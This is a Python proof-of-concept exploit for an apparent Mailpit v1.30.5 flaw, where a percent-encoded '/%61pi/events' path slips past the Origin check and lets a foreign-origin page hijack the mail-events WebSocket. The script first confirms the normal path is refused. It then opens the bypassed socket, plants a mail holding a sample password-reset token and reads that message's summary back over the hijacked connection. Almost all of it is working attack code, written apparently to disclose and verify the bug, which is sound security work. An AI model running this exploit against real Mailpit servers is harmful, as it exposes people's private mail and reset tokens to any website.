#!/usr/bin/env python3
"""Mailpit v1.30.5: CORS/Origin check bypass via percent-encoded path -> cross-site
WebSocket hijacking (regression of CVE-2026-22689 / GHSA-524m-q5m7-79mm).

The CORS check in middleWareFunc runs only if r.RequestURI starts with "/api/".
Go's ServeMux matches routes on the *decoded* path, so "/%61pi/events" is routed to
the /api/events WebSocket handler while the raw RequestURI does not start with "/api/",
so the Origin check is skipped. The upgrader's CheckOrigin always returns true.
A browser keeps "%61" as is in a ws:// URL, so a page on any foreign origin can open
new WebSocket("ws://127.0.0.1:8025/%61pi/events") and receive every new message's
summary (from/to/subject/snippet).
"""
import base64, json, os, smtplib, socket, struct, sys, time, urllib.parse, urllib.request

EVIL = "http://evil.example"

def fail(msg):
    print("FAIL:", msg)
    sys.exit(1)

def ws_open(host, port, path, origin):
    s = socket.create_connection((host, port), timeout=10)
    key = base64.b64encode(os.urandom(16)).decode()
    req = (f"GET {path} HTTP/1.1\r\nHost: {host}:{port}\r\nUpgrade: websocket\r\n"
           f"Connection: Upgrade\r\nSec-WebSocket-Key: {key}\r\nSec-WebSocket-Version: 13\r\n"
           f"Origin: {origin}\r\n\r\n")
    s.sendall(req.encode())
    buf = b""
    while b"\r\n\r\n" not in buf:
        d = s.recv(4096)
        if not d:
            break
        buf += d
    head, _, rest = buf.partition(b"\r\n\r\n")
    status = int(head.split(b" ", 2)[1]) if head.startswith(b"HTTP/") else 0
    return s, status, rest

def recv_exact(s, n, pending):
    while len(pending[0]) < n:
        d = s.recv(65536)
        if not d:
            raise EOFError
        pending[0] += d
    out, pending[0] = pending[0][:n], pending[0][n:]
    return out

def ws_frames(s, rest, deadline):
    pending = [rest]
    while time.time() < deadline:
        s.settimeout(max(0.1, deadline - time.time()))
        try:
            b1, b2 = recv_exact(s, 2, pending)
            ln = b2 & 0x7F
            if ln == 126:
                ln = struct.unpack(">H", recv_exact(s, 2, pending))[0]
            elif ln == 127:
                ln = struct.unpack(">Q", recv_exact(s, 8, pending))[0]
            if b2 & 0x80:
                recv_exact(s, 4, pending)
            payload = recv_exact(s, ln, pending)
        except (socket.timeout, EOFError):
            return
        if b1 & 0x0F == 1:
            yield payload.decode("utf-8", "replace")

def inject_message(base, host, subject, secret):
    body = (f"From: alice@corp.example\r\nTo: dev@corp.example\r\nSubject: {subject}\r\n\r\n"
            f"Your password reset token is {secret}\r\n")
    try:
        with smtplib.SMTP(host, 1025, timeout=10) as c:
            c.sendmail("alice@corp.example", ["dev@corp.example"], body)
        return
    except Exception as e:
        print("  SMTP failed (%s), using send API instead" % e)
    data = json.dumps({"From": {"Email": "alice@corp.example"}, "To": [{"Email": "dev@corp.example"}],
                       "Subject": subject, "Text": f"Your password reset token is {secret}"}).encode()
    urllib.request.urlopen(urllib.request.Request(base + "/api/v1/send", data=data,
                           headers={"Content-Type": "application/json"}), timeout=10).read()

def main():
    if len(sys.argv) != 2:
        fail("usage: proof.py http://127.0.0.1:8025")
    base = sys.argv[1].rstrip("/")
    u = urllib.parse.urlparse(base)
    host, port = u.hostname, u.port or 80
    prefix = u.path.rstrip("/")

    # Control: a foreign-origin WebSocket to the normal path is refused (the CVE-2026-22689 fix)
    s, st, _ = ws_open(host, port, prefix + "/api/events", EVIL)
    s.close()
    print(f"[control] Origin {EVIL} -> {prefix}/api/events : HTTP {st}")
    if st != 403:
        fail("control did not show the Origin rule holding (expected 403)")

    # Gap: the same request with the 'a' of 'api' percent-encoded
    path = prefix + "/%61pi/events"
    s, st, rest = ws_open(host, port, path, EVIL)
    print(f"[bypass]  Origin {EVIL} -> {path} : HTTP {st}")
    if st != 101:
        fail("bypass handshake not accepted")

    secret = "TOKEN-" + base64.b32encode(os.urandom(5)).decode()
    subject = "Password reset " + secret
    time.sleep(0.5)
    inject_message(base, host, subject, secret)
    print(f"  victim receives mail with subject {subject!r}")

    for msg in ws_frames(s, rest, time.time() + 15):
        try:
            ev = json.loads(msg)
        except ValueError:
            continue
        if ev.get("Type") == "new" and secret in json.dumps(ev):
            d = ev["Data"]
            print("  foreign-origin socket received: Subject=%r From=%r Snippet=%r"
                  % (d.get("Subject"), (d.get("From") or {}).get("Address"), d.get("Snippet")))
            s.close()
            print("PROOF: OK")
            sys.exit(0)
    s.close()
    fail("did not receive the new-message event on the hijacked socket")

if __name__ == "__main__":
    main()
